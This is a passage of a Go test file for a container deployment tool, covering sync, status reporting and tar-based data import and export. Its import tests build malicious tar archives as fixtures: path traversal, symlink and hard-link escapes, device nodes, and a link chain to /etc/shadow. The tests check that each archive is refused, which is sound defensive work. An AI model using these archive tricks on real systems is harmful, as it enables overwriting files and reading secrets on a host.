		t.Errorf("a push ran on the parent's server for a marker of another id:\n%s", out)
	}
	if got := strings.TrimSpace(readString(proof + ".reply")); got != "abort" {
		t.Errorf("the holder was answered %q, not abort", got)
	}
}

// A sync whose push's connection is lost (ssh's 255) after a copy that
// completed: what the copy wrote decides, so the child goes on, and the
// operator is told that, never that the sync aborts. Found by hand
// (2026-10-27): "the copy ... failed (255): aborting the sync", then the
// child's finish and deploy ran. --status says it synced: the child
// records its last completed sync itself (remote.SyncedFile), where the
// operator's log, which said it before, has no copy line for a session
// lost (found by hand, 2026-10-27: "never synced" after a sync that
// completed), with whether its parent was on the child's server.
func TestSyncPushLostSaysCopyDecides(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev (%d):\n%s", code, out)
	}
	out, _ := s.run([]string{"FAKE_SSH_LOST_PUSH=1"}, "@dev", "--sync", "--yes")
	if strings.Contains(out, "aborting the sync") || !strings.Contains(out, "what the copy wrote decides how the sync ends") || fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) {
		t.Errorf("a push lost after its copy completed:\n%s", out)
	}
	if out, code := s.run(nil, "@dev", "--status"); code != 0 || !strings.Contains(out, "parent      prod  last synced just now") {
		t.Errorf("--status after a sync whose push was lost once its copy completed (%d):\n%s", code, out)
	}
	// The record says where the parent was, as the sync found it, for --server-info's tree:
	// on the child's server here, then on another.
	where := func() []string {
		return strings.Split(strings.TrimSpace(readString(filepath.Join(s.root, "shop", "dev", remote.SyncedFile))), "\t")
	}
	// Its fourth field is the sync's id, which the sweep tells a holder cut past its copy by.
	if f := where(); len(f) != 4 || f[2] != "same" || !remote.SyncIDPattern.MatchString(f[3]) {
		t.Errorf("the sync's record on one server: %q", f)
	}
	if out, code := s.run([]string{"DEVOPSY_SERVER_PROD=devopsy@one", "SSH_AUTH_SOCK=/tmp/agent.sock"}, "@devopsy@two:dev", "--sync", "--yes"); code != 0 {
		t.Fatalf("a sync across servers (%d):\n%s", code, out)
	}
	if f := where(); len(f) != 4 || f[1] != "devopsy@one:prod" || f[2] != "other" {
		t.Errorf("the sync's record across servers: %q", f)
	}

	// A sync that does not complete (its finish refuses the copy) is no
	// sync to --status.
	os.Remove(filepath.Join(s.root, "shop", "dev", remote.SyncedFile))
	write(t, filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "capabilities", "data", "finish"), "#!/bin/sh\n[ \"$1 $2\" != \"child go\" ] || exit 3\n", 0o755)
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code == 0 {
		t.Fatalf("a sync whose finish child go refuses (%d):\n%s", code, out)
	}
	if out, _ := s.run(nil, "@dev", "--status"); !strings.Contains(out, "never synced") {
		t.Errorf("--status after a sync whose finish refused it:\n%s", out)
	}
}

// --status: the project, its containers and the services with none,
// then the status capability's entries, without a target; with a
// target, the release's record, the last sync and the server's disks
// first. Exit 3 when something needs attention, and --json prints the
// same.
func TestStatus(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "capabilities", "status", "show"), `#!/bin/sh
printf 'info\turl\thttps://%s.example\n' "$COMPOSE_PROJECT_NAME"
printf 'info\turl\thttps://www.%s.example\n' "$COMPOSE_PROJECT_NAME"
printf 'info\trunning\t%s\n' "$DEVOPSY_STATUS_RUNNING"
[ -z "${FAKE_SHOW:-}" ] || printf "$FAKE_SHOW"
`, 0o755)
	out, code := s.run([]string{"FAKE_DB_DOWN=1"}, "--status")
	if code != 0 || !strings.HasPrefix(out, "project     shop\n\ncontainers  app ") || !strings.Contains(out, "  db   exited\n") ||
		!strings.Contains(out, "url         https://shop.example\n            https://www.shop.example\n") || !strings.Contains(out, "running     app\n") {
		t.Fatalf("local status (%d):\n%s", code, out)
	}
	// A service with no container is listed as such.
	if out, code := s.run([]string{"FAKE_ABSENT=db"}, "--status"); code != 0 || !strings.Contains(out, "  db   no container\n") || strings.Count(out, "  db ") != 1 {
		t.Errorf("a service with no container (%d):\n%s", code, out)
	}
	// A project compose cannot read lists its containers all the same,
	// and compose's error is its own commands' to say.
	if out, code := s.run([]string{"FAIL_CONFIG=shop"}, "--status"); code != 0 || strings.Contains(out, "no such file") || !strings.Contains(out, "  app ") {
		t.Errorf("a project compose config fails on (%d):\n%s", code, out)
	}
	// A container restarting needs attention.
	if out, code := s.run([]string{"FAKE_DB_RESTARTING=1"}, "--status"); code != statusWarned || !strings.Contains(out, "  db   restarting\n") {
		t.Errorf("a container restarting (%d):\n%s", code, out)
	}
	// The capability's warning, its fix under it, every key aligned on
	// the longest.
	out, code = s.run([]string{"FAKE_SHOW=warning\tmaintenance\ton\tdevopsy maintenance off\n"}, "--status")
	if code != statusWarned || !strings.Contains(out, "url          https://shop.example\n") || !strings.Contains(out, "maintenance  warning: on\n             | to fix it:\n             | $ devopsy maintenance off\n") {
		t.Errorf("the capability's warning (%d):\n%s", code, out)
	}
	// A line of another format is warned, the others still shown.
	out, code = s.run([]string{"FAKE_SHOW=url https://shop.example\n"}, "--status")
	if code != statusWarned || !strings.Contains(out, "the status capability printed lines that are not") || !strings.Contains(out, `"url https://shop.example"`) || !strings.Contains(out, "https://www.shop.example\n") {
		t.Errorf("a line of another format (%d):\n%s", code, out)
	}
	// --json: the same, as fields.
	stdout, stderr, code := s.runIO([]string{"FAKE_DB_DOWN=1"}, nil, "--status", "--json")
	var r statusReport
	if err := json.Unmarshal(stdout, &r); err != nil || code != 0 || r.Project != "shop" || r.Attention || len(r.Containers) != 2 || r.Containers[1].State != "exited" ||
		len(r.Entries) != 2 || r.Entries[0].Key != "url" || strings.Join(r.Entries[0].Lines, " ") != "https://shop.example https://www.shop.example" {
		t.Errorf("--status --json (%d, %v): %+v\n%s%s", code, err, r, stdout, stderr)
	}
	if out, code := s.run(nil, "@prod", "--status"); code != 0 || !strings.Contains(out, "@prod (devopsy@one:shop/prod)") || !regexp.MustCompile(`\nrelease +none: not released yet\n +\| to release it:\n +\| \$ devopsy @prod --release\n`).MatchString(out) || !regexp.MustCompile(`\ndisks +\S+ .* releases `).MatchString(out) || strings.Contains(out, "containers") {
		t.Fatalf("unreleased status (%d):\n%s", code, out)
	}
	// A current that is a directory (a failed release's containers
	// restarting, Docker making their bind mounts under it as root) is
	// none, as before EnvStatus: --status lists no project (review).
	if err := os.MkdirAll(filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "mnt", "storage"), 0o755); err != nil {
		t.Fatal(err)
	}
	if out, code := s.run(nil, "@prod", "--status"); code != 0 || !regexp.MustCompile(`\nrelease +none: not released yet\n`).MatchString(out) || strings.Contains(out, "containers") {
		t.Fatalf("a current that is a directory (%d):\n%s", code, out)
	}
	os.RemoveAll(filepath.Join(s.root, "shop", "prod", "current"))
	s.releaseProd(nil)
	write(t, filepath.Join(s.root, "shop", "prod", "releases", "19990101000000", remote.FailedFile), "", 0o644)
	out, code = s.run(nil, "@prod", "--status")
	if code != 0 || !strings.Contains(out, "release     "+s.current("prod")[len("releases/"):]) || !strings.Contains(out, "just now") || !strings.Contains(out, "(none earlier kept for --rollback)") || !strings.Contains(out, "url         https://shop-prod.example\n") || !regexp.MustCompile(`\ndisks       \S+ .* releases `).MatchString(out) || strings.Contains(out, "parent") {
		t.Fatalf("prod status (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--status"); code != 0 || !strings.Contains(out, "parent      prod  never synced") {
		t.Fatalf("dev status before a sync (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code != 0 {
		t.Fatalf("sync (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--status"); code != 0 || !strings.Contains(out, "parent      prod  last synced just now") {
		t.Fatalf("dev status after a sync (%d):\n%s", code, out)
	}
}

// A restore under way holds the release lock with its mark there, from
// its first write to its run step: --status says it is restoring, not
// that it did not complete (review), and warns: what it stopped is down.
func TestStatusRestoreRunning(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	base := filepath.Join(s.root, "shop", "prod")
	write(t, filepath.Join(base, remote.SyncIncompleteFile), remote.IncompleteLine("2026-10-27 11:00:00", "20261020000000", remote.IncompleteRestore, "restoring", ""), 0o644)
	// The release lock held: the probes of it (LockBusy, flock -n -s
	// .lock) fail.
	bin := filepath.Join(t.TempDir(), "bin")
	write(t, filepath.Join(bin, "flock"), "#!/bin/sh\ncase \"$*\" in \"-n -s \"*\"/.lock true\") exit 1 ;; esac\nexec "+filepath.Join(filepath.Dir(s.root), "bin", "flock")+" \"$@\"\n", 0o755)
	out, code := s.run([]string{"PATH=" + bin + ":" + filepath.Join(filepath.Dir(s.root), "bin") + ":/usr/bin:/bin"}, "@prod", "--status")
	if code != statusWarned || strings.Contains(out, "did not complete") || !strings.Contains(out, "restoring snapshot 20261020000000") {
		t.Errorf("--status during a restore (%d):\n%s", code, out)
	}
}

// A release never takes over another project's network: the networks a
// project names are its own, or external. Nor does a full restore, whose
// code (an older snapshot's, or another server's) was never checked
// against what owns the networks here now.
func TestReleaseNetworkOwned(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	if out, code := s.run([]string{"FAKE_NETWORK_OWNER=other-prod"}, "@prod", "--release"); code == 0 || !strings.Contains(out, "network shop-prod_default is other-prod's") || !strings.Contains(out, "join its network as external") || s.current("prod") != "" {
		t.Errorf("another project's network (%d):\n%s", code, out)
	}
	if out, code := s.run([]string{"FAKE_NETWORK_OWNER=shop-prod"}, "@prod", "--release"); code != 0 || s.current("prod") == "" {
		t.Errorf("own network (%d):\n%s", code, out)
	}
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	current := s.current("prod")
	s.logs()
	out, code = s.run([]string{"FAKE_NETWORK_OWNER=other-prod"}, "@prod", "--snapshots", "restore", m[1], "--yes")
	docker, _ := s.logs()
	if code == 0 || !strings.Contains(out, "network shop-prod_default is other-prod's") || s.current("prod") != current || strings.Contains(docker, " stop ") {
		t.Errorf("a restore onto another project's network (%d), current %s (was %s):\n%s\n%s", code, s.current("prod"), current, out, docker)
	}
}

// runIO runs devopsy with stdin, stdout and stderr apart.
func (s *syncSetup) runIO(extra []string, stdin []byte, args ...string) (stdout []byte, stderr string, code int) {
	s.t.Helper()
	cmd := exec.Command(binary, args...)
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.env...), extra...)
	cmd.Stdin = bytes.NewReader(stdin)
	var o, e bytes.Buffer
	cmd.Stdout, cmd.Stderr = &o, &e
	// Its own session: no terminal to ask on, whatever runs the tests.
	cmd.SysProcAttr = &syscall.SysProcAttr{Setsid: true}
	_ = cmd.Run()
	// Its stdout is the target's (an export's tar), which may hold any byte.
	s.printedNoProof(extra, e.Bytes())
	return o.Bytes(), e.String(), cmd.ProcessState.ExitCode()
}

// importSpools are the import spools left in dir.
func importSpools(dir string) []string {
	m, _ := filepath.Glob(filepath.Join(dir, ".devopsy-sync.stream.*"))
	return m
}

// tarOf is a tar of files (path: content), directories implied.
func tarOf(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var b bytes.Buffer
	tw := tar.NewWriter(&b)
	var names []string
	for n := range files {
		names = append(names, n)
	}
	sort.Strings(names)
	for _, n := range names {
		if err := tw.WriteHeader(&tar.Header{Name: n, Mode: 0o644, Size: int64(len(files[n])), Typeflag: tar.TypeReg}); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write([]byte(files[n])); err != nil {
			t.Fatal(err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	return b.Bytes()
}

// --export and --import, without a target and on one: a stream through
// the data capability's scripts, a mnt service as a tar of its entries,
// what its stop label says (and what depends on it) stopped around it;
// stdin spooled first, and nothing changed unless it is complete.
func TestExportImport(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	imported := filepath.Join(t.TempDir(), "imported")
	caps := filepath.Join(s.dot, "capabilities", "data")
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho \"dump of $1 from $COMPOSE_PROJECT_NAME custom=$DEVOPSY_DATA_CUSTOM stop=$DEVOPSY_DATA_STOP\"\n", 0o755)
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\n{ echo \"import $1 into $COMPOSE_PROJECT_NAME\"; cat; } > \"$FAKE_IMPORTED\"\n", 0o755)
	env := []string{"FAKE_IMPORTED=" + imported}

	// A stream, own: stopped around the export with what depends on it,
	// said with why, its stdout the data.
	stopped := append(env, "FAKE_DB=stream+own")
	out, errs, code := s.runIO(stopped, nil, "--export", "db")
	docker, _ := s.logs()
	if code != 0 || string(out) != "dump of db from shop custom=db stop=db app\n" || !strings.Contains(errs, "devopsy: stopping db (own) and app (depends on db)") || !strings.Contains(errs, "devopsy: starting db and app") {
		t.Fatalf("--export stream (%d): %q\n%s", code, out, errs)
	}
	if i, j := strings.Index(docker, " stop db app"), strings.Index(docker, " start db app"); i < 0 || j < i {
		t.Errorf("stopped around the export:\n%s", docker)
	}
	// Into a stream: spooled, then the import with it as stdin; a stopped
	// service is never brought up, a running one is, alone.
	if _, errs, code := s.runIO(stopped, []byte("rows\n"), "--import", "db"); code != 0 || readString(imported) != "import db into shop\nrows\n" {
		t.Fatalf("--import stream (%d): %q\n%s", code, readString(imported), errs)
	}
	if docker, _ := s.logs(); strings.Contains(docker, "up -d --wait db") || !strings.Contains(docker, " stop db") {
		t.Errorf("stopped stream import:\n%s", docker)
	}
	if m := importSpools(s.dot); len(m) > 0 {
		t.Errorf("spools left: %v", m)
	}
	os.Remove(imported)
	if _, errs, code := s.runIO(append(env, "FAKE_DB=stream"), []byte("rows\n"), "--import", "db", "--yes"); code != 0 || !strings.Contains(readString(imported), "rows") {
		t.Fatalf("--import running stream (%d):\n%s", code, errs)
	}
	if docker, _ := s.logs(); !strings.Contains(docker, "up -d --wait --no-deps db") || strings.Contains(docker, " stop db") {
		t.Errorf("running stream import:\n%s", docker)
	}
	// A stream database imported, its app import: the app down for the
	// load and back after it, the database up alone; a worker depending
	// on it without a stop label is named, left running.
	os.Remove(imported)
	_, errs, code = s.runIO(append(env, "FAKE_DB=stream", "FAKE_APP=mnt+import", "FAKE_WORKER=none"), []byte("rows\n"), "--import", "db")
	docker, _ = s.logs()
	if code != 0 || !strings.Contains(errs, "devopsy: stopping app (import)\n") || !strings.Contains(errs, "devopsy: warning: worker depends on db and keeps running while it is imported: label it devopsy.data.stop=import, or never to keep it running") || readString(imported) != "import db into shop\nrows\n" {
		t.Fatalf("an import app (%d):\n%s", code, errs)
	}
	inOrder := func(what, log string, want ...string) {
		t.Helper()
		rest := log
		for _, w := range want {
			i := strings.Index(rest, w)
			if i < 0 {
				t.Errorf("%s: missing %q in order:\n%s", what, w, log)
				return
			}
			rest = rest[i+len(w):]
		}
	}
	inOrder("an import app", docker, " stop app\n", " up -d --wait --no-deps db\n", " start app\n")
	if strings.Contains(docker, "stop db") || strings.Contains(docker, "stop app worker") {
		t.Errorf("an import app, docker:\n%s", docker)
	}
	// An explicit never silences it.
	if _, errs, _ := s.runIO(append(env, "FAKE_DB=stream", "FAKE_APP=mnt+never", "FAKE_WORKER=-+never"), []byte("rows\n"), "--import", "db"); strings.Contains(errs, "keeps running") {
		t.Errorf("never, still named:\n%s", errs)
	}
	s.logs()
	// Nothing on stdin imports nothing.
	os.Remove(imported)
	if _, errs, code := s.runIO(stopped, nil, "--import", "db"); code == 0 || !strings.Contains(errs, "nothing on stdin: nothing imported") || readString(imported) != "" {
		t.Errorf("empty stdin (%d):\n%s", code, errs)
	}
	if docker, _ := s.logs(); strings.Contains(docker, " stop db") {
		t.Errorf("empty stdin stopped db:\n%s", docker)
	}

	// rsync: a tar of the service's entries of mnt, made in the image.
	write(t, filepath.Join(s.dot, "mnt", "storage", "old.txt"), "local\n", 0o644)
	out, errs, code = s.runIO(nil, nil, "--export", "app")
	docker, _ = s.logs()
	mnt := filepath.Join(s.dot, "mnt")
	if code != 0 || !strings.Contains(docker, "run --rm --name devopsy-export-") || !strings.Contains(docker, "--mount type=bind,source="+mnt+"/storage,target=/x/storage,readonly devopsy.internal/util:5 sh -c ") || !strings.Contains(docker, " sh storage\n") {
		t.Fatalf("--export rsync (%d):\n%s\n%s", code, errs, docker)
	}
	var names []string
	for tr := tar.NewReader(bytes.NewReader(out)); ; {
		h, err := tr.Next()
		if err != nil {
			break
		}
		names = append(names, strings.TrimSuffix(h.Name, "/"))
	}
	if !slices.Contains(names, "storage/old.txt") {
		t.Errorf("tar members: %v", names)
	}
	// An entry that is a symlink here is refused both ways, before
	// anything stops: tar carries only the link (an export that succeeds
	// empty), and the image's /mnt never reaches its target.
	real := filepath.Join(mnt, "storage.real")
	if err := os.Rename(filepath.Join(mnt, "storage"), real); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("storage.real", filepath.Join(mnt, "storage")); err != nil {
		t.Fatal(err)
	}
	for _, args := range [][]string{{"--export", "app"}, {"--import", "app"}} {
		_, errs, code := s.runIO(nil, tarOf(t, map[string]string{"storage/new.txt": "new\n"}), args...)
		if docker, _ := s.logs(); code == 0 || !strings.Contains(errs, "mnt/storage is a symlink") || strings.Contains(docker, "run --rm --name devopsy-") || strings.Contains(docker, " stop ") {
			t.Errorf("%s of a symlinked entry (%d):\n%s\n%s", args[0], code, errs, docker)
		}
	}
	os.Remove(filepath.Join(mnt, "storage"))
	if err := os.Rename(real, filepath.Join(mnt, "storage")); err != nil {
		t.Fatal(err)
	}
	// Tars made member by member. A directory needs its x bit: GNU tar
	// sets a directory's mode once it leaves its members, by name, so
	// ./storage at 0644 refused storage/dir/htpasswd on Linux, where
	// macOS's bsdtar sets modes at the end.
	member := func(tw *tar.Writer, h *tar.Header, data string) {
		h.Mode, h.Size = 0o644, int64(len(data))
		if h.Typeflag == tar.TypeDir {
			h.Mode = 0o755
		}
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write([]byte(data)); err != nil {
			t.Fatal(err)
		}
	}
	reaching := func(members func(tw *tar.Writer)) []byte {
		var b bytes.Buffer
		tw := tar.NewWriter(&b)
		members(tw)
		if err := tw.Close(); err != nil {
			t.Fatal(err)
		}
		return b.Bytes()
	}
	// Its import empties each entry the tar carries, then extracts its
	// members, in a container that mounts that entry alone, without a
	// network, never all of mnt (review of 2026-10-23, round 3): the
	// service whose entry it is runs meanwhile unless its stop label
	// says otherwise (never, the default, here), and its owner can swap a
	// directory the extraction just made for a link to ../<another
	// entry> (renameat2's RENAME_EXCHANGE, or a link in place of a
	// directory a tar implies without a member of its own, as tarOf's
	// do): GNU tar follows it and writes the tar's files, as root, into
	// that entry. Checked on alpine 3.22's tar with the app as 10001
	// without capabilities, mounting only its entry: auth/htpasswd of
	// another entry replaced with the tar's. Members are selected by the
	// names the archive gives the entry (GNU tar matches ./storage/x only
	// by ./storage), each read from the whole spool.
	write(t, filepath.Join(mnt, "auth", "htpasswd"), "admin:secret\n", 0o644)
	dotted := reaching(func(tw *tar.Writer) {
		member(tw, &tar.Header{Name: "./storage/", Typeflag: tar.TypeDir}, "")
		member(tw, &tar.Header{Name: "./storage/new.txt", Typeflag: tar.TypeReg}, "new\n")
		member(tw, &tar.Header{Name: "storage/dir/htpasswd", Typeflag: tar.TypeReg}, "pwned\n")
	})
	if _, errs, code := s.runIO(nil, dotted, "--import", "app"); code != 0 || readString(filepath.Join(mnt, "storage", "new.txt")) != "new\n" || readString(filepath.Join(mnt, "auth", "htpasswd")) != "admin:secret\n" {
		t.Fatalf("--import rsync (%d):\n%s", code, errs)
	}
	if _, err := os.Stat(filepath.Join(mnt, "storage", "old.txt")); err == nil {
		t.Errorf("the entry was not emptied first")
	}
	// The spool mounted read-only and read there, never on the
	// container's stdin (Docker's stream is slow).
	if docker, _ := s.logs(); !regexp.MustCompile(`run --rm --name devopsy-import-shop-[0-9]+-extract-0 --label devopsy.env=shop --label devopsy.task=import --network none --mount type=bind,source=`+regexp.QuoteMeta(mnt)+`/storage,target=/mnt/storage --mount type=bind,source=[^ ]*/\.devopsy-sync\.stream\.[^ ,]*,target=/in/\.devopsy-sync\.stream\.[^ ,]*,readonly devopsy.internal/util:5 sh -c `).MatchString(docker) || !strings.Contains(docker, `*) tar -C /mnt -xf "$src" --numeric-owner --overwrite --no-wildcards -- "$@" ;;`) || !regexp.MustCompile(` sh /in/\.devopsy-sync\.stream\.[^ ]* storage `+localMap+` \./storage storage\n`).MatchString(docker) || strings.Contains(docker, "-extract-0 -i ") || strings.Contains(docker, ":/mnt devopsy-util") || strings.Contains(docker, " stop app") || strings.Contains(docker, "-owners-") {
		t.Errorf("rsync import:\n%s", docker)
	}
	// An entry that is a file: made empty when missing, for its
	// container to mount, then written in place; one the tar carries as
	// the other kind is refused before anything changes (the mount point
	// could not be replaced).
	file := []string{"FAKE_APP_MOUNT=/app.ini"}
	if _, errs, code := s.runIO(file, tarOf(t, map[string]string{"app.ini": "[x]\n"}), "--import", "app"); code != 0 || readString(filepath.Join(mnt, "app.ini")) != "[x]\n" {
		t.Errorf("--import of a file entry (%d):\n%s", code, errs)
	}
	if docker, _ := s.logs(); !strings.Contains(docker, " --network none --mount type=bind,source="+mnt+"/app.ini,target=/mnt/app.ini --mount type=bind,source=") || !regexp.MustCompile(` sh /in/[^ ]* app\.ini `+localMap+` app\.ini\n`).MatchString(docker) {
		t.Errorf("--import of a file entry:\n%s", docker)
	}
	if _, errs, code := s.runIO(file, tarOf(t, map[string]string{"app.ini/x": "x"}), "--import", "app"); code == 0 || !strings.Contains(errs, "the tar carries mnt/app.ini as a directory, and it is a file here: nothing imported") || readString(filepath.Join(mnt, "app.ini")) != "[x]\n" {
		t.Errorf("--import of a directory over a file entry (%d):\n%s", code, errs)
	}
	s.logs()
	// An entry its labels own goes to its owner once extracted, before
	// the import counts as complete (a tar made anywhere carries its
	// maker's owners), in a container that mounts that entry alone. Not
	// on macOS, as before up (review of 2026-10-23, round 2): Docker
	// Desktop's file sharing may refuse the chown, and any container
	// user writes the Mac's files anyway.
	_, errs, code = s.runIO([]string{"FAKE_APP_OWNER=10001:10001"}, tarOf(t, map[string]string{"storage/new.txt": "new\n"}), "--import", "app")
	docker, _ = s.logs()
	owners := regexp.MustCompile(`run --rm --name devopsy-import-shop-[0-9]+-owners-0 --label devopsy.env=shop --label devopsy.task=import --network none --mount type=bind,source=` + regexp.QuoteMeta(mnt) + `/storage,target=/mnt/storage devopsy.internal/util:5 sh -c set -eu`).MatchString(docker)
	if code != 0 || owners != (runtime.GOOS != "darwin") || strings.Contains(errs, "devopsy: giving mnt/storage to 10001:10001\n") != (runtime.GOOS != "darwin") || strings.Contains(docker, ":/mnt devopsy-util") {
		t.Errorf("--import of an owned entry (%d), the owners' container %v:\n%s\n%s", code, owners, errs, docker)
	}
	// A truncated tar, or one carrying what the service does not mount,
	// changes nothing.
	whole := tarOf(t, map[string]string{"storage/other.txt": strings.Repeat("x", 2000)})
	if _, errs, code := s.runIO(nil, whole[:700], "--import", "app"); code == 0 || !strings.Contains(errs, "stdin is not a complete tar") || readString(filepath.Join(mnt, "storage", "new.txt")) != "new\n" {
		t.Errorf("truncated tar (%d):\n%s", code, errs)
	}
	if _, errs, code := s.runIO(nil, tarOf(t, map[string]string{"db/x": "x"}), "--import", "app"); code == 0 || !strings.Contains(errs, "the tar carries db, which is not app's data (mnt/storage): nothing imported") {
		t.Errorf("foreign entry (%d):\n%s", code, errs)
	}
	if _, errs, code := s.runIO([]string{"FAKE_APP_EXCLUDE=storage"}, tarOf(t, map[string]string{"storage/x": "x"}), "--import", "app"); code == 0 || !strings.Contains(errs, "the tar carries storage, which app's "+cli.DataExcludeLabel+" leaves out here: nothing imported") {
		t.Errorf("an excluded entry (%d):\n%s", code, errs)
	}
	if docker, _ := s.logs(); strings.Contains(docker, "devopsy-import-") && strings.Contains(docker, "sh -c") {
		t.Errorf("extracted a refused tar:\n%s", docker)
	}
	// An empty tar is a tar: what it does is the extraction's, never the
	// import hook's, however few entries it carries.
	if _, errs, _ := s.runIO(nil, tarOf(t, nil), "--import", "app"); !strings.Contains(errs, "importing app: mnt/") || strings.Contains(errs, "capabilities/data/import") {
		t.Errorf("an empty tar:\n%s", errs)
	}
	s.logs()
	if m := importSpools(s.dot); len(m) > 0 {
		t.Errorf("spools left: %v", m)
	}
	// A tar whose members reach past the entries it names is refused
	// before anything is emptied, as one naming a foreign entry is. GNU
	// tar (the util image's, checked on alpine 3.22) extracts each of
	// these through to another entry, or refuses it only after the
	// entries were emptied, or empties the container's root:
	//
	// - storage/../db/x: tar refuses the member ("contains '..'") once
	//   mnt/storage is emptied: the data gone, nothing imported.
	// - storage as a symlink to db, then storage/x: tar removes the
	//   emptied mnt/storage (a running container keeps the inode it
	//   bind-mounts), links it to db and writes db/x.
	// - storage/h a hard link to db/secret, then storage/h: --overwrite
	//   writes through the link, into db's file.
	// - ../x for a service mounting mnt whole: tarEntries lists "..",
	//   which nothing checks then, and the emptying step runs on
	//   /mnt/.., the container's root, mnt included: all of it gone.
	//
	// Bug: tarEntries keeps only each member's first path component and
	// never looks at link targets or member types, and with "." nothing
	// is checked at all. FAIL_TAR keeps the fake from touching files: what
	// counts is that the import's container never runs.
	for _, c := range []struct {
		name  string
		mount string
		tar   []byte
	}{
		{"storage/../db/x", "/storage", reaching(func(tw *tar.Writer) {
			member(tw, &tar.Header{Name: "storage/../db/x", Typeflag: tar.TypeReg}, "evil\n")
		})},
		{"storage a symlink to db", "/storage", reaching(func(tw *tar.Writer) {
			member(tw, &tar.Header{Name: "storage", Typeflag: tar.TypeSymlink, Linkname: "db"}, "")
			member(tw, &tar.Header{Name: "storage/x", Typeflag: tar.TypeReg}, "evil\n")
		})},
		{"storage/h a hard link to db/secret", "/storage", reaching(func(tw *tar.Writer) {
			member(tw, &tar.Header{Name: "storage/h", Typeflag: tar.TypeLink, Linkname: "db/secret"}, "")
			member(tw, &tar.Header{Name: "storage/h", Typeflag: tar.TypeReg}, "evil\n")
		})},
		{"../x", "/storage", reaching(func(tw *tar.Writer) {
			member(tw, &tar.Header{Name: "../x", Typeflag: tar.TypeReg}, "evil\n")
		})},
		// mnt itself: its owner and mode are no entry's.
		{"./", "/storage", reaching(func(tw *tar.Writer) {
			member(tw, &tar.Header{Name: "./", Typeflag: tar.TypeDir}, "")
			member(tw, &tar.Header{Name: "./storage/x", Typeflag: tar.TypeReg}, "fine\n")
		})},
		// Device nodes and FIFOs, anywhere (review of 2026-10-23, round
		// 3): GNU tar as root makes them in shared/mnt on the host, where
		// bind mounts are not nodev, and the owners' step then gives one
		// to the entry's owner, the app's UID: a block device of the
		// server's disk (b 8 0), 0666 in the tar, is the raw disk for any
		// user on the host. A tar of an entry never needs one.
		{"storage/disk a block device", "/storage", reaching(func(tw *tar.Writer) {
			member(tw, &tar.Header{Name: "storage/", Typeflag: tar.TypeDir}, "")
			member(tw, &tar.Header{Name: "storage/disk", Typeflag: tar.TypeBlock, Devmajor: 8}, "")
		})},
		{"storage/tty a character device", "/storage", reaching(func(tw *tar.Writer) {
			member(tw, &tar.Header{Name: "storage/tty", Typeflag: tar.TypeChar, Devmajor: 5}, "")
		})},
		{"storage/pipe a FIFO", "/storage", reaching(func(tw *tar.Writer) {
			member(tw, &tar.Header{Name: "storage/pipe", Typeflag: tar.TypeFifo}, "")
		})},
		// A bind source made a link out of mnt through another link of
		// the tar (review of 2026-10-23, round 4): storage/x -> . never
		// descends, so each x/.. pair path.Clean cancels climbs one
		// directory for real. Judged lexically, storage/w's target was
		// storage/etc/shadow, inside its entry; GNU tar extracts both
		// links (checked in devopsy.internal/util:5, one container mounting
		// storage alone), and on the server `realpath
		// shared/mnt/storage/w` was /etc/shadow, which Docker follows for
		// a bind of mnt/storage/w. A link alone is the data's
		// (TestImportAppAbsoluteLink); the ways a tar's links can lead a
		// bind source are linkAtBind's (TestTarLinks).
		{"storage/w, a bind source, a link out of mnt through storage/x", "/storage/w", reaching(func(tw *tar.Writer) {
			member(tw, &tar.Header{Name: "storage/", Typeflag: tar.TypeDir}, "")
			member(tw, &tar.Header{Name: "storage/x", Typeflag: tar.TypeSymlink, Linkname: "."}, "")
			member(tw, &tar.Header{Name: "storage/w", Typeflag: tar.TypeSymlink, Linkname: strings.Repeat("x/", 12) + strings.Repeat("../", 12) + "etc/shadow"}, "")
		})},
		// Names no plain path, which each entry's extraction could not
		// select its members by, and an entry both a file and a directory.
		{"././storage/x", "/storage", reaching(func(tw *tar.Writer) {
			member(tw, &tar.Header{Name: "././storage/x", Typeflag: tar.TypeReg}, "x\n")
		})},
		{"storage//x", "/storage", reaching(func(tw *tar.Writer) {
			member(tw, &tar.Header{Name: "storage//x", Typeflag: tar.TypeReg}, "x\n")
		})},
		{"storage a file and a directory", "/storage", reaching(func(tw *tar.Writer) {
			member(tw, &tar.Header{Name: "storage", Typeflag: tar.TypeReg}, "x\n")
			member(tw, &tar.Header{Name: "storage/x", Typeflag: tar.TypeReg}, "x\n")
		})},
	} {
		_, errs, code := s.runIO([]string{"FAIL_TAR=1", "FAKE_APP_MOUNT=" + c.mount}, c.tar, "--import", "app")
		if docker, _ := s.logs(); code == 0 || strings.Contains(docker, "run --rm --name devopsy-import-") {
			t.Errorf("a tar reaching out of its entries, %s (%d), the import's container ran:\n%s", c.name, code, errs)
		}
		if !strings.Contains(errs, "devopsy: error: the tar has a member ") || !strings.Contains(errs, ": nothing imported") {
